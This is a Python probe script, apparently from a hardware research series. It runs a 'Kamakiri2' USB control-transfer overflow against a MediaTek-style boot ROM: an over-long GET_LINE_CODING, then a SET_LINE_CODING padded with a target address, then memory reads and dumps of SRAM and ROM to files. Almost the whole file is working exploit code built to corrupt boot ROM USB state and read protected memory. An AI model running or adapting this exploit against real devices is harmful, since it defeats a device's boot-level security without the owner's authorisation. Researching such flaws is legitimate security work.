"""Probe 20 - Kamakiri2 over-long GET_LINE_CODING as the FIRST CDC traffic.

Every earlier attempt at this died before it started: p08 and p09 applied
KamakiriPl's 8-byte SET_LINE_CODING first, which wedges the CDC control
endpoint, so the over-long GET_LINE_CODING that Kamakiri2 depends on could
never run.

Here the session does nothing to EP0 except the ordinary 7-byte
SET_LINE_CODING / SET_CONTROL_LINE_STATE that the handshake needs, then the
over-long GET_LINE_CODING (bRequest 0x25, wLength 8) is the first unusual
CDC traffic, and the overflow follows immediately.

Read-only: the overflow corrupts BROM USB state, it writes no flash.
"""
import json
import struct
import sys
import time

from brom_usb import Log, Port, hx, release

log = Log("p20_kamakiri2_first")
res = {}
P = None
DEV = None


def save():
    with open("p20_result.json", "w") as f:
        json.dump(res, f, indent=2)


def connect(max_wait=1800):
    from brom_usb import handshake, wait_device
    import usb.util
    for attempt in range(1, max_wait):
        time.sleep(8.0)
        dev = wait_device(timeout=6, log=log)
        if dev is None:
            log(f"  device not present (attempt {attempt})")
            continue
        try:
            usb.util.claim_interface(dev, 1)
        except Exception:
            pass
        try:
            dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
            dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
        except Exception:
            pass
        if handshake(dev, log=log, tries=4):
            log(f"session up (attempt {attempt})")
            return Port(dev, log)
        log(f"  handshake refused (attempt {attempt})")
        release(dev)
    return None


def echo(data):
    if isinstance(data, int):
        data = bytes([data])
    P.write(data)
    back = P.read(len(data), timeout=500)
    if back != data:
        log(f"  echo mismatch sent={data.hex()} got={back.hex()}")
    return back == data


def da(mode, addr, length):
    if not echo(0xDA):
        return None, b""
    echo(struct.pack(">I", mode))
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", length))
    st = P.read(2)
    if st == b"\x00\x00":
        out = b""
        t0 = time.time()
        while len(out) < length and time.time() - t0 < 4:
            try:
                out += P.read(length - len(out), timeout=900)
            except Exception:
                break
        P.read(2)
        return st, out
    return st, b""


def read32(addr, dwords=4):
    if not echo(0xD1):
        return None, b""
    echo(struct.pack(">I", addr))
    echo(struct.pack(">I", dwords))
    st = P.read(2)
    if st == b"\x00\x00":
        out = P.read(dwords * 4, timeout=1500)
        P.read(2)
        return st, out
    return st, b""


def show(tag, st, data):
    log(f"{tag:<38} status={st.hex() if st else None} data={hx(data, 48) if data else ''}")


def strings(data, minlen=6):
    out, cur = [], b""
    for c in data:
        if 32 <= c < 127:
            cur += bytes([c])
        else:
            if len(cur) >= minlen:
                out.append(cur.decode())
            cur = b""
    if len(cur) >= minlen:
        out.append(cur.decode())
    return out


P = connect()
if P is None:
    log("no BROM session")
    sys.exit(1)
DEV = P.dev

try:
    log("\n########## baseline ##########")
    show("READ32 0x02000000", *read32(0x02000000))
    show("0xDA 0x02000000", *da(0, 0x02000000, 0x10))

    log("\n########## FIRST CDC traffic: over-long GET_LINE_CODING (0xA1/0x25, 8) ##########")
    linecode = None
    try:
        linecode = DEV.ctrl_transfer(0xA1, 0x25, 0, 0, 8, timeout=800)
        log(f"  GET_LINE_CODING(8) -> {hx(bytes(linecode), 32)}")
    except Exception as e:
        log(f"  over-long GET_LINE_CODING failed: {repr(e)}")

    if not linecode:
        # fall back to the 7-byte read, then over-read it ourselves
        try:
            linecode = DEV.ctrl_transfer(0xA1, 0x21, 0, 0, 7, timeout=800)
            log(f"  plain GET_LINE_CODING(7) -> {hx(bytes(linecode), 32)}")
        except Exception as e:
            log(f"  plain GET_LINE_CODING failed: {repr(e)}")
    if not linecode:
        raise SystemExit(3)

    for target in (0x02000000, 0x1000D000, 0x100A00, 0x02005E80):
        log(f"\n### overflow target {target:#x}")
        try:
            DEV.ctrl_transfer(0x21, 0x20, 0, 0,
                              bytes(linecode) + struct.pack("<I", target), timeout=800)
        except Exception as e:
            log(f"  SET_LINE_CODING overflow: {repr(e)}")
        try:
            DEV.ctrl_transfer(0x80, 0x06, 0x02FF, 0, 9, timeout=800)
        except Exception as e:
            log(f"  GET_DESCRIPTOR: {repr(e)}")
        for a in (0x0, 0x40, 0x10000, 0x2000000):
            show(f"0xDA {a:#x}", *da(0, a, 0x10))
        show("READ32 0x02000000", *read32(0x02000000))
        alive = echo(0xFD) and len(P.read(4, timeout=500)) == 4
        log(f"  pipe alive: {alive}")
        res[f"after_{target:x}"] = {"alive": alive}
        if not alive:
            log("  pipe dead, stopping")
            break

    log("\n########## dump whatever reads ##########")
    for addr, length, name in ((0x02000000, 0x1000, "p20_sram.bin"),
                               (0x0, 0x20, "p20_rom0.bin")):
        st, data = da(0, addr, length)
        if data:
            with open(name, "wb") as f:
                f.write(data)
            log(f"dumped {name}: {len(data)} bytes")
            for s in strings(data)[:60]:
                log(f"   {s}")
        else:
            log(f"no read at {addr:#x} ({st.hex() if st else None})")
except Exception as e:
    log("aborted:", repr(e))
finally:
    save()
    release(P.dev)
    log("result: p20_result.json   log:", log.path)
